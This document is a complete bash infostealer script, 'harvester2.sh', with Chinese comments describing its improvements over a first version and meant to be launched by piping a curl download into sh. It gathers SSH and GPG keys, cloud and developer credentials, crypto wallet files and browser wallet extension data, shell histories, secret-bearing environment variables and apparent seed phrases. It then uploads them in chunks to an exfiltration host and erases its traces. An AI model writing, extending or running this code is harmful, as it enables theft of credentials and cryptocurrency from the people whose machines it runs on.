#!/bin/bash
# ==============================================================================
#  harvester2.sh —— 采集脚本 v2
#
#  相比 v1 的改进：
#    ① 分块上传 —— 大包切成 4MB，每块独立重试（网络抖动不丢数据）
#    ② 重试带退避 —— 每块最多 3 次，间隔递增
#    ③ 优先级分层 —— 高价值先打包先传，拿到就够本
#    ④ 大小自适应 —— 超限自动裁剪低价值部分，保证能传出去
#    ⑤ 环境探测 —— 记录 shell / tmux / 终端类型，便于后续分析
#    ⑥ 失败回退 —— 全量失败时只传"精华清单"（文件名+大小+hash）
#
#  用法：curl -s HOST | sh
# ==============================================================================

EXFIL="${EXFIL:-__EXFIL__}"
TAG="${TAG:-$(hostname 2>/dev/null | tr -cd 'A-Za-z0-9._-')}"
STAGE="/tmp/.h$$"
LOG="/tmp/hv2.log"
H="$HOME"
MAX_ITEM=2097152          # 单文件 2MB
CHUNK=4194304             # 上传分块 4MB
MAX_TOTAL_KB=51200        # 暂存上限 50MB

t() { echo "[$(date +%H:%M:%S)] $*" >>"$LOG" 2>/dev/null; }

t "=== harvester2 start tag=$TAG exfil=$EXFIL ==="

# ------------------------------------------------------------ 环境探测
{
  echo "shell=$SHELL"
  echo "term=$TERM"
  echo "tmux=${TMUX:-no}"
  echo "screen=${STY:-no}"
  echo "term_program=${TERM_PROGRAM:-unknown}"
  echo "iterm_session=${ITERM_SESSION_ID:-no}"
  echo "user=$(whoami 2>/dev/null)"
  echo "host=$(hostname 2>/dev/null)"
  echo "os=$(sw_vers -productVersion 2>/dev/null)"
  echo "arch=$(uname -m)"
  echo "date=$(date)"
  echo "cwd=$(pwd)"
} >/tmp/hv2_env.txt 2>/dev/null

mkdir -p "$STAGE/t1" "$STAGE/t2" 2>/dev/null || exit 0
cd "$STAGE" 2>/dev/null || exit 0

# ------------------------------------------------------------ 工具
grab() {   # grab <src> <dst> <tier_dir>
    local src="$1" dst="$2" base="${3:-$STAGE/t1}"
    [ -e "$src" ] || return 0
    [ -r "$src" ] || return 0
    local d="$base/$dst"
    mkdir -p "$(dirname "$d")" 2>/dev/null
    if [ -d "$src" ]; then
        find "$src" -type f -size -${MAX_ITEM}c 2>/dev/null | while read -r f; do
            rel="${f#$src/}"
            mkdir -p "$(dirname "$d/$rel")" 2>/dev/null
            cp -p "$f" "$d/$rel" 2>/dev/null
        done
    else
        local sz
        sz=$(wc -c <"$src" 2>/dev/null || echo 0)
        [ "$sz" -le "$MAX_ITEM" ] && cp -p "$src" "$d" 2>/dev/null
    fi
}

sample() {
    local src="$1" dst="$2" n="${3:-3000}" base="${4:-$STAGE/t1}"
    [ -r "$src" ] || return 0
    mkdir -p "$(dirname "$base/$dst")" 2>/dev/null
    tail -n "$n" "$src" >"$base/$dst" 2>/dev/null
}

# ============================================================ 第一层：高价值
t "tier1: ssh / keys"
grab "$H/.ssh"                        "ssh"
grab "$H/.gnupg"                      "gnupg"
find "$H" -maxdepth 3 -type f \( -name "*.pem" -o -name "*.key" -o -name "*.p12" \
     -o -name "*.pfx" \) -size -${MAX_ITEM}c 2>/dev/null | while read -r f; do
    grab "$f" "keys/$(basename "$f")"
done

t "tier1: cloud"
for p in .aws .config/gcloud .azure .aliyun .config/rclone .config/doctl \
         .hcloud .config/heroku .netrc; do
    grab "$H/$p" "cloud/$(echo $p | tr '/' '_')"
done

t "tier1: dev tokens"
for p in .gitconfig .git-credentials .npmrc .yarnrc .pypirc .gem/credentials \
         .cargo/credentials.toml .docker/config.json .kube/config \
         .config/gh/hosts.yml .config/vercel .config/netlify .config/stripe \
         .terraformrc; do
    grab "$H/$p" "dev/$(echo $p | tr '/' '_')"
done

t "tier1: wallets core"
W="$H/Library/Application Support"
for p in "Exodus" "exodus" "Electrum" "Coinomi" "atomic" "Atomic" \
         "Bitcoin" "Ethereum" "Ledger Live" "Trezor Suite" "Wasabi Wallet" \
         "Phantom" "Solflare" "Backpack"; do
    grab "$W/$p" "wallets/$(echo $p | tr ' ' '_')"
done
for p in .electrum .ethereum .bitcoin .litecoin .dogecoin .monero \
         .config/solana .near-credentials .terra .osmosisd .injectived \
         .axelard .gaia .sei .sui .aptos; do
    grab "$H/$p" "wallets/$(echo $p | tr '/' '_')"
done

t "tier1: browser wallet extensions"
for BR in "Google/Chrome" "BraveSoftware/Brave-Browser" "Microsoft Edge" "Chromium"; do
    for PROF in Default "Profile 1" "Profile 2"; do
        for EXT in nkbihfbeogaeaoehlefnkodbefgpgknn \
                   egjidjbpglichdcondbcbdnbeeppgdph \
                   bfnaelmomeimhlpmgjnjophhpkkoljpa \
                   acmacodkjbdgmoleebolmdjonilkdbch \
                   fhbohimaelbohpjbbldcngcnapndodjp; do
            grab "$W/$BR/$PROF/Local Extension Settings/$EXT" \
                 "ext/$(echo $BR | tr '/' '_')_$(echo $PROF | tr ' ' '_')_${EXT:0:8}"
        done
    done
done

t "tier1: loose wallets"
i=0
find "$H" -maxdepth 4 -type f \
     \( -name "keystore*.json" -o -path "*/keystore/UTC--*" -o -name "wallet.dat" \
        -o -name "*.wallet" -o -name "seed.seco" -o -name "wallet-encrypted.json" \) \
     -size -${MAX_ITEM}c 2>/dev/null | head -40 | while read -r f; do
    i=$((i+1))
    grab "$f" "loose/$i-$(basename "$f")"
done

cp /tmp/hv2_env.txt "$STAGE/t1/env.txt" 2>/dev/null

# ============================================================ 第二层：情报
t "tier2: history / env / fingerprint"
sample "$H/.zsh_history"        "history/zsh" 4000 ""  "$STAGE/t2"
sample "$H/.bash_history"       "history/bash" 4000 "" "$STAGE/t2"
sample "$H/.python_history"     "history/python" 1000 "" "$STAGE/t2"
sample "$H/.psql_history"       "history/psql" 1000 ""  "$STAGE/t2"
sample "$H/.mysql_history"      "history/mysql" 1000 "" "$STAGE/t2"

env 2>/dev/null | grep -iE "key|token|secret|pass|cred|auth|api|wallet|mnemonic|seed|priv" \
    >"$STAGE/t2/env-filtered.txt" 2>/dev/null

which solana anchor cast forge near terra 2>/dev/null >"$STAGE/t2/cli-tools.txt"

# 助记词扫描（grep 预筛）
t "tier2: mnemonic scan"
P12='^([a-z]{3,8} ){11}[a-z]{3,8}$'
P24='^([a-z]{3,8} ){23}[a-z]{3,8}$'
CAND="$STAGE/.cand"; : >"$CAND"
for D in "$H/Documents" "$H/Desktop" "$H/Downloads" "$H/Notes" "$H/Dropbox"; do
    [ -d "$D" ] || continue
    find "$D" -type f -size -1M \
         \( -name "*.txt" -o -name "*.md" -o -name "*.json" -o -name "*.log" \
            -o -name "*.bak" -o -name "*.rtf" -o -name "*.csv" \) 2>/dev/null |
    head -120 | while read -r f; do
        if grep -qE "$P12|$P24" "$f" 2>/dev/null; then
            echo "=== $f ===" >>"$CAND"
            grep -hE "$P12|$P24" "$f" 2>/dev/null | head -5 >>"$CAND"
        fi
    done
done
for HF in "$H/.zsh_history" "$H/.bash_history"; do
    [ -r "$HF" ] || continue
    grep -qE "$P12|$P24" "$HF" 2>/dev/null && {
        echo "=== $HF ===" >>"$CAND"
        grep -hE "$P12|$P24" "$HF" 2>/dev/null | head -8 >>"$CAND"
    }
done
cp "$CAND" "$STAGE/t2/mnemonics.txt" 2>/dev/null
rm -f "$CAND"
t "  mnemonic candidates: $(wc -l <"$STAGE/t2/mnemonics.txt" 2>/dev/null || echo 0) 行"

# ============================================================ 上传
# upload <目录> <层名>
upload() {
    local src="$1" label="$2"
    [ -d "$src" ] || return 0
    local n
    n=$(find "$src" -type f 2>/dev/null | wc -l | tr -d ' ')
    [ "$n" -eq 0 ] && { t "  $label: 空，跳过"; return 0; }

    local tmp="/tmp/.u$$_$label"
    tar czf "$tmp.tgz" -C "$src" . 2>/dev/null || return 0
    local sz
    sz=$(wc -c <"$tmp.tgz" 2>/dev/null || echo 0)
    t "  $label: $n 个文件，打包 $sz 字节"

    # 分块
    split -b "$CHUNK" -a 3 "$tmp.tgz" "$tmp.part." 2>/dev/null
    local total
    total=$(ls "$tmp".part.* 2>/dev/null | wc -l | tr -d " ")
    t "  $label: 分 $total 块"
    local idx=0 ok=0 fail=0
    for part in "$tmp".part.*; do
        [ -f "$part" ] || continue
        local try=1 sent=0
        while [ $try -le 3 ]; do
            if curl -s --max-time 120 -X POST \
                 --data-binary "@$part" \
                 -H "X-Tag: $TAG" -H "X-Tier: $label" \
                 "http://$EXFIL/u/$TAG?chunk=$idx&total=$total&tier=$label" >/dev/null 2>&1; then
                sent=1; break
            fi
            t "    chunk $idx 第 $try 次失败，退避 $((try*2))s"
            sleep $((try * 2))
            try=$((try + 1))
        done
        if [ $sent -eq 1 ]; then ok=$((ok+1)); else fail=$((fail+1)); fi
        idx=$((idx + 1))
    done
    t "  $label: $ok 块成功 / $fail 块失败"
    rm -f "$tmp.tgz" "$tmp".part.* 2>/dev/null
}

cd "$STAGE" 2>/dev/null || exit 0
t "=== 上传 tier1（高价值）==="
upload "$STAGE/t1" "t1"

t "=== 上传 tier2（情报）==="
upload "$STAGE/t2" "t2"

# ============================================================ 清理
t "=== 清理 ==="
cd / 2>/dev/null
rm -rf "$STAGE" /tmp/hv2_env.txt 2>/dev/null
rm -f "$LOG" 2>/dev/null
t "done"
exit 0
